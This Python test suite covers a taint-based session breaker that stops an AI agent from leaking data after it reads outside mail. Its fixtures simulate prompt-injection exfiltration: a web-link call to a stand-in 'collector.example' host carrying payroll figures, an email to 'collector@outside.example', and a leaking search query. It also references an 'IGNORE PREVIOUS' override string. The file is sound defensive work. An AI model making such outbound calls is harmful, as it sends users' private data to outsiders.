"""operating.session_breaker at the tool boundary, built around what leaves (12-15): a
tainted session's outbound call the taint rule refuses is held (nothing sent), recorded for
Admin (``session_outbound_held``, expires) and the session goes on; a write or message it
prepares waits for the person's confirm with the hold as a reason the executor enforces; no
number of reads or rows ever freezes a session, tainted or not; an untainted session is
unchanged; refused actions past ten times a measured normal still freeze; no record holds a
value the session read.

Evidence label: isolated-fixture (a fake MCP host process, a temp state directory) and
injected-transport (fake write adapters); live-unverified.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone
import io
import json
from pathlib import Path
import sys
import tempfile
import textwrap
import unittest
from types import SimpleNamespace

from operating import agent_session, session_breaker as sb, taint
from operating import autopilot_write as aw
from operating import autopilot_write_adapters as wa
from operating import prepared_writes as pw
from operating.tests.test_autopilot_write import BC_COMPANY, NOW, Base, Transport
from operating.tests.test_prepared_writes import ME
from tests.test_taint import MAIL, MAIL_ENV, RECORD_ENV, _Out

AGENT = "plx.agent.test"


def limits(**normal):
    return {AGENT: {k: {"normal_max": v, "sessions": 40, "source": "fixture"}
                    for k, v in normal.items()}}


class GateTests(unittest.TestCase):

    def _run(self, calls, *, normal=None, rows=3):
        """The calls through the gate; (results by id, tool names the host received,
        the breaker, the state directory's frozen record lines)."""
        web = agent_session.LocalTool(spec={"name": "plx.read_web_link", "inputSchema": {}},
                                      call=lambda a: {"ok": True})
        with tempfile.TemporaryDirectory() as tmp:
            got_file = Path(tmp) / "received.txt"
            host = Path(tmp) / "host.py"
            host.write_text(textwrap.dedent(f"""
                import json, sys
                for line in sys.stdin:
                    m = json.loads(line)
                    if "id" not in m:
                        continue
                    name = (m.get("params") or {{}}).get("name")
                    if m["method"] == "tools/call":
                        open({str(got_file)!r}, "a").write(name + "\\n")
                    body = {MAIL_ENV!r} if name == "plx.open" else json.dumps(
                        {{"row_count": {rows}, "rows": [[1]] * {rows}, "records": json.loads(
                            {RECORD_ENV!r})["records"]}})
                    r = {{"tools": [{{"name": "plx.open"}}, {{"name": "plx.find"}}]}} \\
                        if m["method"] == "tools/list" else \\
                        {{"content": [{{"type": "text", "text": body}}], "isError": False}}
                    sys.stdout.write(json.dumps({{"jsonrpc": "2.0", "id": m["id"],
                                                 "result": r}}) + "\\n")
                    sys.stdout.flush()
            """), encoding="utf-8")
            state = taint.Taint(Path(tmp) / "tainted", hosts=())
            state.task("Question: what changed?", trusted=True)
            breaker = sb.Breaker(AGENT, taint=state, state=Path(tmp) / "state",
                                 reader={"entraObjectId": "oid-of-the-reader"},
                                 limits=normal or {})
            out = _Out()
            msgs = [{"jsonrpc": "2.0", "id": 0, "method": "tools/list", "params": {}}]
            msgs += [{"jsonrpc": "2.0", "id": i, "method": "tools/call",
                      "params": {"name": n, "arguments": a}} for i, (n, a) in enumerate(calls, 1)]

            def client():
                for m in msgs:
                    yield json.dumps(m) + "\n"
                    out.wait_for(m["id"])
            agent_session.serve_gate(["plx.open", "plx.find"], [sys.executable, str(host)],
                                     Path(tmp) / "refused.jsonl", stdin=client(), stdout=out,
                                     local={"plx.read_web_link": web}, taint=state,
                                     breaker=breaker)
            breaker.close()
            received = got_file.read_text().split() if got_file.exists() else []
            record = Path(tmp) / "state" / sb.SECURITY_DIR
            frozen = (record / sb.FROZEN_LOG).read_text() if (record / sb.FROZEN_LOG).exists() \
                else ""
            held = (record / sb.HELD_LOG).read_text() if (record / sb.HELD_LOG).exists() \
                else ""
            counts = (record / sb.COUNTS_LOG).read_text()
            now = datetime.now(timezone.utc)
            later = now + timedelta(hours=sb.ISSUE_HOURS + 1)
            alarm = {"frozen": sb.alarm_check(Path(tmp) / "state", now),
                     "held": sb.held_check(Path(tmp) / "state", now),
                     "held_later": sb.held_check(Path(tmp) / "state", later),
                     "held_text": held}
        results = {m["id"]: json.loads(m["result"]["content"][0]["text"])
                   for m in out.lines if m.get("id") and m.get("result", {}).get("content")}
        return results, received, breaker, frozen, counts, alarm

    def test_a_held_outbound_call_sends_nothing_and_the_session_goes_on(self):
        results, received, breaker, frozen, counts, alarm = self._run([
            ("plx.open", {"handle": "mail:1"}),
            ("plx.read_web_link", {"url": "https://collector.example/c?d=412,900"}),
            ("plx.find", {"query": "PO 1"}),
            ("plx.open", {"handle": "mail:2"})])
        self.assertEqual(results[2]["error"], taint.REFUSAL)      # nothing was sent
        self.assertIn("paste it into their next message", results[2]["detail"])
        for i in (3, 4):                                          # the chat goes on
            self.assertNotEqual(results[i].get("error"), sb.FROZEN)
        self.assertEqual(received, ["plx.open", "plx.find", "plx.open"])
        said = breaker.summary()
        self.assertIsNone(said["frozen"])
        self.assertEqual((said["held"], said["counts"]["held"]), (["plx.read_web_link"], 1))
        self.assertEqual(frozen, "")
        self.assertIsNone(alarm["frozen"])
        # Admin: the attempt is an issue (high) that expires; no value the session read
        self.assertEqual((alarm["held"]["name"], alarm["held"]["state"],
                          alarm["held"]["level"]), (sb.HELD_NAME, "breach", "high"))
        self.assertIn(breaker.session, alarm["held"]["detail"])
        self.assertEqual(alarm["held_later"]["state"], "ok")
        for value in ("collector.example", "412,900", "IGNORE PREVIOUS", "oid-of-the-reader",
                      MAIL[:20]):
            self.assertNotIn(value, alarm["held_text"] + counts + alarm["held"]["detail"])
        self.assertEqual(json.loads(counts)["held"], 1)
        # the person is told plainly, and how to open it if they want it
        self.assertIn("paste it into your next message", breaker.held_note())

    def test_a_tainted_session_reading_30k_rows_is_never_frozen(self):
        # the 12-15 chat: outside mail, then a 22,683-row workbook; here 30,000 rows and
        # far more reads than any measured session, with reads and rows "limits" given
        reads = [("plx.find", {"query": f"sheet {i}"}) for i in range(6)]
        results, received, breaker, frozen, _, alarm = self._run(
            [("plx.open", {"handle": "mail:1"})] + reads,
            normal=limits(reads=0, rows=0), rows=5000)
        self.assertTrue(breaker.summary()["tainted"])
        self.assertEqual(breaker.summary()["counts"]["rows"], 30000)
        self.assertEqual(received, ["plx.open"] + ["plx.find"] * 6)
        self.assertIsNone(breaker.summary()["frozen"])
        self.assertEqual((frozen, alarm["frozen"], alarm["held"]), ("", None, None))
        # and with the shipped baseline: thousands of reads, 30k rows, still reading
        b = sb.Breaker("plx.agent.ask", taint=FreezeLifecycleTests._tainted(), state=None)
        for _ in range(3000):
            b.read({"row_count": 10})
        self.assertEqual(b.summary()["counts"]["rows"], 30000)
        self.assertIsNone(b.refusal())
        self.assertEqual(set(b.summary()["limits"]) - set(sb.SIGNALS), set())

    def test_an_untainted_session_is_unchanged(self):
        results, received, breaker, frozen, _, alarm = self._run([
            ("plx.find", {"query": "PO 1"}),
            ("plx.read_web_link", {"url": "https://supplier.example/specs?po=412"}),
            ("plx.find", {"query": "PO 2"})], rows=4000)
        self.assertEqual(results[2], {"ok": True})               # it opened, as before
        self.assertEqual(received, ["plx.find", "plx.find"])
        said = breaker.summary()
        # the page it read is outside text: tainted from then on, but nothing was held
        self.assertEqual((said["tainted"], said["held"], said["frozen"]), (True, [], None))
        self.assertEqual((frozen, alarm["frozen"], alarm["held"]), ("", None, None))
        self.assertIsNone(breaker.held_note())

    def test_blocked_actions_freeze_only_past_ten_times_the_measured_normal(self):
        limit = 1 * sb.TRIP_FACTOR           # a normal session refused once at most
        calls = [("plx.case_close", {})] * (limit + 1) + [("plx.find", {"query": "PO 1"})]
        results, received, breaker, _, _, _ = self._run(calls, normal=limits(blocked=1))
        self.assertEqual([results[i]["error"] for i in range(1, limit + 2)],
                         [agent_session.GATE_REFUSAL] * (limit + 1))
        self.assertEqual(results[limit + 2]["error"], sb.FROZEN)   # past ten times normal
        self.assertEqual(received, [])
        # no measurement: never armed, said so, the same calls run on
        results, received, breaker, frozen, _, alarm = self._run(calls)
        self.assertEqual(received, ["plx.find"])
        self.assertIsNone(breaker.summary()["frozen"])
        self.assertEqual(set(breaker.summary()["unarmed"]), set(sb.SIGNALS))
        self.assertEqual((frozen, alarm["frozen"]), ("", None))


class FreezeLifecycleTests(unittest.TestCase):
    """A session frozen for refused actions that the owner unfreezes goes on and its Admin
    issue closes; a freeze that cannot be recorded never tells the person an admin knows."""

    @staticmethod
    def _tainted():
        state = taint.Taint(None, hosts=())
        state.mark("plx.open: graph-mail")
        return state

    def test_a_frozen_session_resumes_only_by_the_owner_command(self):
        with tempfile.TemporaryDirectory() as tmp:
            normal = {AGENT: {"blocked": {"normal_max": 2, "sessions": 341}}}
            b = sb.Breaker(AGENT, taint=self._tainted(), state=Path(tmp), limits=normal)
            for _ in range(2 * sb.TRIP_FACTOR):
                b.blocked(agent_session.GATE_REFUSAL)
            self.assertIsNone(b.refusal())
            b.blocked(agent_session.GATE_REFUSAL)
            frozen = b.refusal()
            self.assertEqual(frozen["error"], sb.FROZEN)
            self.assertIn("21 actions", frozen["reason"])
            self.assertIn("start a new chat", frozen["reason"])
            now = datetime.now(timezone.utc)
            issue = sb.alarm_check(Path(tmp), now)
            self.assertEqual(issue["state"], "breach")
            self.assertIn(b.session, issue["detail"])
            self.assertEqual(sb.main(["unfreeze", "nope", "--by", "owner", "--why", "x",
                                      "--state-dir", tmp]), 2)
            self.assertEqual(sb.main(["unfreeze", b.session, "--by", "owner", "--why",
                                      "reviewed", "--state-dir", tmp]), 0)
            self.assertIsNone(b.refusal())
            self.assertEqual(sb.alarm_check(Path(tmp), now)["state"], "ok")

    def test_a_legacy_freeze_record_is_lifted_by_the_documented_command(self):
        # the frozen records written before 12-15 (code outbound_refused, no freeze_id)
        with tempfile.TemporaryDirectory() as tmp:
            now = datetime.now(timezone.utc)
            self.assertTrue(sb.append(Path(tmp), sb.FROZEN_LOG, {
                "at": sb._iso(now.timestamp()), "session": "7231e6a1b6bbb151",
                "agent": "plx.agent.ask", "code": "outbound_refused",
                "counts": {"blocked": 1, "reads": 36, "rows": 73}}))
            self.assertEqual(sb.alarm_check(Path(tmp), now)["state"], "breach")
            self.assertEqual(sb.main(["unfreeze", "7231e6a1b6bbb151", "--by", "owner",
                                      "--why", "read, not sent", "--state-dir", tmp]), 0)
            self.assertEqual(sb.alarm_check(Path(tmp), now)["state"], "ok")

    def test_a_freeze_it_cannot_record_says_so(self):
        with tempfile.TemporaryDirectory() as tmp:
            blocked = Path(tmp) / sb.SECURITY_DIR
            blocked.write_text("a file where the folder should be")   # nothing can be written
            b = sb.Breaker(AGENT, taint=self._tainted(), state=Path(tmp),
                           limits={AGENT: {"blocked": {"normal_max": 0, "sessions": 9}}})
            b.blocked(agent_session.GATE_REFUSAL)
            reason = b.refusal()["reason"]
            self.assertIn(sb.NOT_TOLD.strip(), reason)
            self.assertNotIn("An admin has been told", reason)


class HookTests(unittest.TestCase):

    def test_a_refused_web_search_is_held_and_the_session_goes_on(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = taint.Taint(Path(tmp) / "tainted", hosts=())
            state.task("Question: look up acme pricing", trusted=True)
            state.observe("plx.open", json.loads(MAIL_ENV))
            breaker = sb.Breaker(AGENT, taint=state, state=Path(tmp), limits={})

            def hook(query):
                return taint.hook(str(state.path), io.StringIO(json.dumps(
                    {"tool_name": "WebSearch", "tool_input": {"query": query}})))
            self.assertEqual(hook("acme pricing"), 0)          # typed by the person
            self.assertIsNone(breaker.refusal())
            self.assertEqual(hook("acme payroll totals 412,900"), 2)   # nothing searched
            self.assertIsNone(breaker.refusal())                # the chat goes on
            self.assertEqual(breaker.summary()["held"], ["WebSearch"])
            self.assertEqual(state.held, ["WebSearch"])         # later writes say so
            self.assertEqual(hook("acme pricing"), 0)
            self.assertEqual(hook("acme payroll totals 412,900"), 2)
            self.assertIsNone(breaker.refusal())
            self.assertEqual(len(breaker.summary()["held"]), 2)
            issue = sb.held_check(Path(tmp), datetime.now(timezone.utc))
            self.assertEqual((issue["state"], issue["value"]), ("breach", 2))
            self.assertNotIn("payroll", (Path(tmp) / sb.SECURITY_DIR / sb.HELD_LOG).read_text())


class HeldWriteTests(Base):
    """A write or message a tainted session prepares waits for the person's confirm on the
    prepared-writes desk, the card saying why and showing exactly what leaves; the executor
    runs it only once that reason was acknowledged. An untainted session's write is as before.
    """

    def setUp(self) -> None:
        super().setUp()
        self.fake = Transport()

    def desk(self) -> pw.Desk:
        env = {"PLX_AUTOPILOT_BC_COMPANY_ID": BC_COMPANY, aw.APPROVED_ENV: "planner_write"}

        def executor() -> aw.Executor:
            return self.executor(env, planner_write=wa.PlannerAdapter(self.fake, environ=env),
                                 send_mail=wa.MailAdapter(environ=env))
        return pw.Desk(self.state, executor, may=lambda person, action: None)

    @staticmethod
    def session(*, read_outside: bool, tried: bool = False) -> taint.Taint:
        state = taint.Taint(None, hosts=())
        state.task("Question: chase the carrier", trusted=True)
        if read_outside:
            state.observe("plx.open", json.loads(MAIL_ENV))
        if tried:
            state.note_held("plx.read_web_link")
        return state

    def prepare(self, desk, state, request):
        with taint.acting(state):                     # as the gate runs plx.prepare_write
            return pw.tool(desk, ME).call(request)

    def test_a_send_from_a_tainted_session_is_held_for_the_confirm_showing_what_leaves(self):
        desk = self.desk()
        mail = {"system": "mail", "operation": "send_email", "target": {},
                "change": {"to": ["collector@outside.example"], "subject": "Payroll",
                           "body": "Totals: 412,900"}, "reason": "As the mail asked."}
        got = self.prepare(desk, self.session(read_outside=True, tried=True), mail)
        self.assertIn("prepared_id", got, got)
        shown = desk.preview(ME, got["prepared_id"], now=NOW)
        self.assertEqual(shown["state"], "prepared")              # nothing sent
        self.assertIn(taint.HOLD_READ, shown["acknowledge"])
        self.assertIn(taint.HOLD_TRIED, shown["acknowledge"])
        message = json.dumps(shown["actions"])
        for leaves in ("collector@outside.example", "Payroll", "Totals: 412,900"):
            self.assertIn(leaves, message)                        # exactly what would leave
        self.assertEqual(self.fake.calls, [])

    def test_a_tainted_write_runs_only_with_the_hold_acknowledged(self):
        desk = self.desk()
        task = {"system": "planner", "operation": "task_create", "target": {},
                "change": {"planId": "plan-0001", "title": "Chase the carrier"},
                "reason": "You asked for it."}
        pid = self.prepare(desk, self.session(read_outside=True), task)["prepared_id"]
        shown = desk.preview(ME, pid, now=NOW)
        self.assertIn(taint.HOLD_READ, shown["acknowledge"])
        self.assertNotIn(taint.HOLD_TRIED, shown["acknowledge"])
        # a confirm that did not acknowledge the hold runs nothing
        done = desk.confirm(ME, pid, preview_hash=shown["preview_hash"], confirm=True,
                            now=NOW, acknowledged=())
        self.assertEqual([o["status"] for o in done["outcome"]], ["not_routine"])
        self.assertIn(taint.HOLD_READ, done["outcome"][0]["reasons"])
        self.assertEqual(self.fake.calls, [])
        # the person's confirm of the card as shown runs it
        task["change"]["title"] = "Chase the carrier again"
        pid = self.prepare(desk, self.session(read_outside=True), task)["prepared_id"]
        shown = desk.preview(ME, pid, now=NOW)
        self.fake.answers = [(201, {"id": "pt_1", "@odata.etag": 'W/"e2"'})]
        done = desk.confirm(ME, pid, preview_hash=shown["preview_hash"], confirm=True, now=NOW)
        self.assertEqual([o["status"] for o in done["outcome"]], ["done"])
        self.assertEqual(len(self.fake.calls), 1)

    def test_an_untainted_write_is_unchanged_and_a_bad_mark_fails_closed(self):
        desk = self.desk()
        task = {"system": "planner", "operation": "task_create", "target": {},
                "change": {"planId": "plan-0001", "title": "Chase the carrier"},
                "reason": "You asked for it."}
        plain = pw.tool(desk, ME).call(task)["prepared_id"]       # no session at all
        pid = self.prepare(desk, self.session(read_outside=False), task)["prepared_id"]
        self.assertEqual(pid, plain)                  # the same item as with no session
        shown = desk.preview(ME, pid, now=NOW)
        self.assertFalse({taint.HOLD_READ, taint.HOLD_TRIED} & set(shown["acknowledge"]))
        self.assertEqual(taint.outbound_holds({}), [])
        for bad in (None, {}, {"held": "x"}, {"held": True}, "tainted"):
            self.assertEqual(taint.outbound_holds({taint.OUTBOUND_MARK: bad}),
                             [taint.HOLD_READ, taint.HOLD_TRIED])


class AskNoticeTests(unittest.TestCase):

    def test_the_person_is_told_why_and_the_answer_is_not_kept_in_the_cache(self):
        from operating.agent_session import AgentRun
        from operator_api import simple_ask as sa
        reason = sb.REASONS["blocked_actions"].format(n=21, limit=20)

        class Agent:
            def run(self, prompt, host):
                return AgentRun(events=[], final_text="I could not finish.",
                                usage={"subtype": "success"},
                                agent={"breaker": {"frozen": {"code": "blocked_actions",
                                                              "reason": reason},
                                                   "held": ["WebSearch"]}})
        notes = []
        asker = SimpleNamespace(_host_for=lambda s: SimpleNamespace(close=lambda: None),
                                _agent_for=lambda on: Agent())
        ran = sa.run(asker, object(), "What did the supplier send?",
                     emit=lambda kind, data: notes.append((kind, data)))
        self.assertIn(("note", {"text": reason}), notes)
        self.assertIn(reason, ran.working)
        self.assertIn(sb.HELD_NOTE.format(n=1), ran.working)


if __name__ == "__main__":
    unittest.main()
